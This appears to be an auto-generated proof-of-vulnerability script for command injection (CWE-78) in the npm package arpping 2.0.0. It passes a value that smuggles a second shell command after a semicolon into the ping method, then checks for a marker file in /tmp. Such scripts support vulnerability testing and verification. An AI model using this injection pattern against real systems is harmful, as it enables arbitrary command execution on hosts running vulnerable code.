// Auto-generated PoV skeleton for arpping_2.0.0 (CWE-78)
// Package: arpping
const fs = require('fs');
const target = require('arpping');

try {
    // instantiate the arpping object with default options
    const arpping = new target();

    // invoke the scanning method with a payload that attempts command injection
    // using a semicolon as the shell separator
    arpping.ping('127.0.0.1; touch /tmp/deltapov_pwn', (err, results) => {
        // ignore results; the goal is to trigger the injected command
    });
} catch (e) {
    // swallow any errors to keep the script running
}

if (fs.existsSync('/tmp/deltapov_pwn')) {
    console.log("DELTATAINT_TRIGGERED");
} else {
    console.log("no_trigger");
}